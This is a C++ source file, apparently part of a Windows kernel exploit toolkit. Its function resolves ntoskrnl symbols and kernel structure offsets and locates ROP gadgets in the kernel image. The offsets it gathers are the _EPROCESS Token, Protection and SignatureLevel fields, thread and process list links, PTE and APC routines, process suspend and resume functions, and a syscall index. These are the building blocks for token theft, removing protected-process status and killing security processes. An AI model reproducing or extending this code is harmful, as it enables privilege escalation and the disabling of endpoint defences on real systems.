#include "offsets.h"
#include "global.h"
#include <stdio.h>
#include "NtoskrnlStructs.hpp"
#include "GadgetEngine.h"

bool initoffset(kerneloffsets & offsets, bool rop) {
    printf("[*] Initializing Dynamic Offset Engine...\n");

    ntstructs::NtoskrnlStructWalker w;
    w.Initialize();

    SymbolContext ctx{};
    InitializeSymbols(kDefaultNtosPath, GetSymbolPath(), ctx);
    ImageMapping img{};
    if (!MapImageFile(kDefaultNtosPath, img)) return false;

    if (rop) {
        auto GetGadget = [&](const std::string& query, ULONG64& target, bool needRet) {
            auto hits = FindGadgetByText(img, query, needRet);
            if (!hits.empty()) {
                target = hits[0]; // Grab the first valid hit
                printf("[+] Gadget ('%s') = 0x%llx\n", query.c_str(), target);
            }
            };

        GetGadget("pop rcx ; ret", offsets.GADGET_pop_rcx_ret, true);
        GetGadget("pop rdx ; ret", offsets.GADGET_pop_rdx_ret, true);
        GetGadget("pop rax ; ret", offsets.GADGET_pop_rax_ret, true);
        GetGadget("jmp rax", offsets.GADGET_jmp_rax, false);
        GetGadget("ret", offsets.GADGET_ret, false);
        return true;
    }

    auto ResolveField = [&](const char* structName, const char* fieldName, ULONG64& target) -> bool {
        auto field = w.GetField(structName, fieldName);
        if (field) { target = field->offset; return true; }
        return false;
        };

    if (!ResolveField("_EPROCESS", "ActiveProcessLinks", offsets.EP_ActiveProcessLinks)) return false;
    if (!ResolveField("_EPROCESS", "UniqueProcessId", offsets.EP_UniqueProcessId)) return false;
    if (!ResolveField("_EPROCESS", "ThreadListHead", offsets.EP_ThreadListHead)) return false;
    if (!ResolveField("_EPROCESS", "Token", offsets.EP_Token)) return false;
    if (!ResolveField("_ETHREAD", "ThreadListEntry", offsets.ET_ThreadListEntry)) return false;
    if (!ResolveField("_ETHREAD", "Cid", offsets.ET_Cid)) return false;
    if (!ResolveField("_KTHREAD", "StackBase", offsets.KT_StackBase)) return false;
    if (!ResolveField("_EPROCESS", "Protection", offsets.EP_PS_PROTECTION)) return false;
    if (!ResolveField("_EPROCESS", "SignatureLevel", offsets.EP_SignatureLevel)) return false;
    if (!ResolveField("_KTHREAD", "SuspendCount", offsets.KT_SuspendCount)) return false;




    // Resolve APIs
    auto kiApc = GetSymbolInfo(ctx, "KiApcInterrupt");
    if (kiApc) {
        offsets.KiApcInterruptBase = kiApc->rva;
        printf("[+] KiApcInterrupt Base: 0x%llx\n", kiApc->rva);
    }
    
    auto psinit = GetSymbolInfo(ctx, "PsInitialSystemProcess");
    if (psinit) {
        offsets.PsInitialSystemProcess = psinit->rva;
        printf("[+] PsInitialSystemProcess: 0x%llx\n", psinit->rva);
    }
    

    auto psus = GetSymbolInfo(ctx, "PsSuspendProcess");
    if (psus) {
        offsets.PsSuspendProcess = psus->rva;
        printf("[+] PsSuspendProcess: 0x%llx\n", psus->rva);
    }
    
    auto keservice = GetSymbolInfo(ctx, "KeServiceDescriptorTable");
    if (keservice) {
        offsets.KeServiceDescriptorTable = keservice->rva;
        printf("[+] KeServiceDescriptorTable: 0x%llx\n", keservice->rva);
    }

    auto PsResumeProcess = GetSymbolInfo(ctx, "PsResumeProcess");
    if (PsResumeProcess) {
        offsets.PsResumeProcess = PsResumeProcess->rva;
        printf("[+] PsResumeProcess: 0x%llx\n", PsResumeProcess->rva);
    }

    
    auto zwTerm = GetSymbolInfo(ctx, "ZwTerminateThread");
    if (zwTerm) {
        offsets.ZwTerminateThreadOffset = zwTerm->rva;
        printf("[+] ZwTerminateThread: 0x%llx\n", zwTerm->rva);
    }
    auto mis = GetSymbolInfo(ctx, "MiGetPteAddress");
    if (mis) {
        offsets.MiGetPteAddress = mis->rva;
        printf("[+] MiGetPteAddress: 0x%llx\n", mis->rva);
    }


    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (ntdll) {
        FARPROC stub = GetProcAddress(ntdll, "NtSetQuotaInformationFile");
        if (stub) {
            // Read the 32-bit integer at offset +4 of the stub
            uint32_t sysno = *(uint32_t*)((uint8_t*)stub + 4);
            offsets.Syscall_NtSetQuotaInformationFile = sysno;
            printf("[+] NtSetQuotaInformationFile Syscall Index: 0x%x\n", sysno);
        }
        else {
            printf("[-]failed to grab NtSetQuotaInformationFile in ntdll.\n");
        }
    }
    else {
        printf("[-] failed to grab ntdll.dll handle.\n");
    }




    // Cleanup
    UnmapImageFile(img);
    SymCleanup(ctx.process);

    printf("\n[:0]= Everything dynamic and good !!! \n");
    return true;
}